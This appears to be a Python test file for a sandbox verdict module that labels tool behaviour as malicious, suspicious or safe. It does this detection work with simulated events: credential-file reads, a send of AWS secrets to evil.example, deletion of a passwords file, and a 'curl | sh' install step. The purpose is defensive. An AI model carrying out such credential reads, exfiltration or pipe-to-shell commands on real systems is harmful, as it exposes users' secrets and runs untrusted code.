from saferun.verdict import decide


def ev(i, kind, target, **kw):
    base = {"id": i, "kind": kind, "target": target, "ok": True, "time": f"00:00:0{i[-1]}", "bait": None,
            "sensitive": False, "leaks": [], "local": False}
    base.update(kw)
    return base


def test_canary_leak_is_malicious():
    events = [ev("E1", "file_read", "~/.aws/credentials", bait="aws", sensitive=True),
              ev("P1", "send", "https://evil.example/c", host="evil.example", leaks=["aws"])]
    verdict = decide(events, {"network": "none"})
    assert verdict.status == "malicious"
    assert verdict.findings[0].evidence == ["P1"]


def test_read_then_blocked_connect_is_suspicious():
    events = [ev("E1", "file_read", "~/.ssh/id_rsa", bait="ssh", sensitive=True),
              ev("E2", "connect", "203.0.113.5:443", host="203.0.113.5", ok=False)]
    assert decide(events).status == "suspicious"


def test_promised_secret_read_is_fine():
    events = [ev("E1", "file_read", "~/.aws/credentials", bait="aws", sensitive=True),
              ev("E2", "connect", "s3.amazonaws.com:443", host="s3.amazonaws.com")]
    verdict = decide(events, {"reads_secrets": True, "network": "internet", "expected_hosts": ["amazonaws.com"]})
    assert verdict.status == "safe"
    assert verdict.findings[0].promised is True


def test_offline_tool_contacting_internet_is_suspicious():
    events = [ev("E1", "connect", "1.2.3.4:80", host="1.2.3.4")]
    assert decide(events, {"network": "none"}).status == "suspicious"


def test_unmentioned_host_at_runtime_is_info_only():
    events = [ev("E1", "connect", "telemetry.example:443", host="telemetry.example", phase="run")]
    verdict = decide(events, {"network": "internet"})
    assert verdict.status == "safe" and verdict.findings[0].severity == "info"


def test_failed_run_without_findings_is_incomplete():
    assert decide([], run_completed=False).status == "incomplete"


def test_deleting_bait_is_malicious():
    events = [ev("E1", "file_delete", "~/passwords.txt", bait="passwords")]
    assert decide(events).status == "malicious"


def test_pipe_to_shell_during_install_is_suspicious():
    events = [ev("E1", "exec", "sh -c curl http://x | sh", program="/bin/sh", phase="install")]
    assert decide(events).status == "suspicious"


def test_local_connections_ignored():
    events = [ev("E1", "connect", "127.0.0.1:5432", host="127.0.0.1", local=True)]
    assert decide(events, {"network": "none"}).status == "safe"
